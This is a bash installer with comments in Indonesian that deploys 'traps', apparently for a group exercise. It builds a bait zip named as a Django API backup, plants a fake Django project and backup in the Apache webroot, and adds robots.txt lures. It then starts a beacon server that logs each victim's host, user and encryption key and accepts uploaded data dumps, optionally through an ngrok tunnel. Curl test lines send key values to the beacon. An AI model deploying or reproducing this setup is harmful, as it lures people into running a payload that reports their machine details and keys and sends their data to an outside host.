#!/usr/bin/env bash
# Pasang / bangun ulang jebakan di laptop lain (teman satu kelompok).
#
#   ./traps/install_traps.sh [IP_BEACON | URL_NGROK] [PORT_BEACON] [NAMA_ZIP]
#
# Contoh:
#   ./traps/install_traps.sh                                  # IP LAN otomatis, :8080
#   ./traps/install_traps.sh https://xxxx.ngrok-free.dev 8080 # 1 tunnel ngrok (lure+beacon)
#
# Tanpa argumen: IP dideteksi otomatis, port 8080, nama django_api_backup_20251226.
# Dijalankan dari ROOT repo (folder yang ada manage.py).
set -euo pipefail

ROOT="$(cd "$(dirname "$0")/.." && pwd)"
cd "$ROOT"
[ -f manage.py ] || { echo "Jalankan dari dalam folder repo (manage.py tidak ada): $ROOT" >&2; exit 1; }

IP="${1:-$(hostname -I | awk '{print $1}')}"
PORT="${2:-8080}"
NAME="${3:-django_api_backup_20251226}"

echo "== 1/4 bangun zip umpan ($NAME, beacon $IP:$PORT, key acak per mesin)"
python3 traps/build_linux_auto.py --host "$IP" --port "$PORT" --name "$NAME" --key ''

echo "== 2/4 tulis project 'Django' palsu ke traps/django_site"
python3 traps/django_decoy.py --root traps/django_site

echo "== 3/4 tulis juga ke webroot Apache (kalau bisa ditulis)"
if [ -w /var/www/html ]; then
  python3 traps/django_decoy.py --root /var/www/html/api
  mkdir -p /var/www/html/backup
  cp "traps/dist/$NAME.zip" /var/www/html/backup/
  printf 'User-agent: *\nDisallow: /backup/\nDisallow: /api/\nDisallow: /console/\n' > /var/www/html/robots.txt
  echo "   /var/www/html/api + /var/www/html/backup/$NAME.zip siap"
else
  echo "   (lewati: /var/www/html tidak bisa ditulis — bukan root/www-data?)"
fi

echo "== 4/4 selesai"
cat <<EOF

Langkah berikut:
  1. beacon (harus jalan, kalau tidak key korban tidak tercatat):
       python3 traps/beacon_server.py --port $PORT --dir traps/dist --log traps/beacon.log
  2. sajikan Django ke LAN (route /robots.txt, /backup/, /api/... ikut):
       ./scripts/serve_lan.sh
  3. uji cepat:
       curl -s  http://$IP:$PORT/beacon?h=x\\&u=y\\&k=$(printf 'ab%.0s' {1..16})
       curl -sI http://$IP:$PORT/$NAME.zip
       curl -s  http://$IP:8000/api/.env | head -5
       curl -s  http://$IP:8000/api/settings.py | head -5
       curl -s  http://$IP:8000/api/api/v1/users/
  4. lihat korban masuk:
       tail -f traps/beacon.log

Catatan ngrok (1 tunnel cukup):
  - ngrok http 8000   (tunnel ke Django, bukan ke :8080)
  - build zip dengan host URL ngrok: ./traps/install_traps.sh https://xxxx.ngrok-free.dev 8080
  - Django punya /beacon dan /upload sendiri (config/api_compat.py) -> lure, /backup/<zip>,
    beacon, dan upload dump semuanya lewat satu port :8000.
  - tamu non-browser tidak kena halaman interstitial ngrok (payload pakai urllib).
EOF
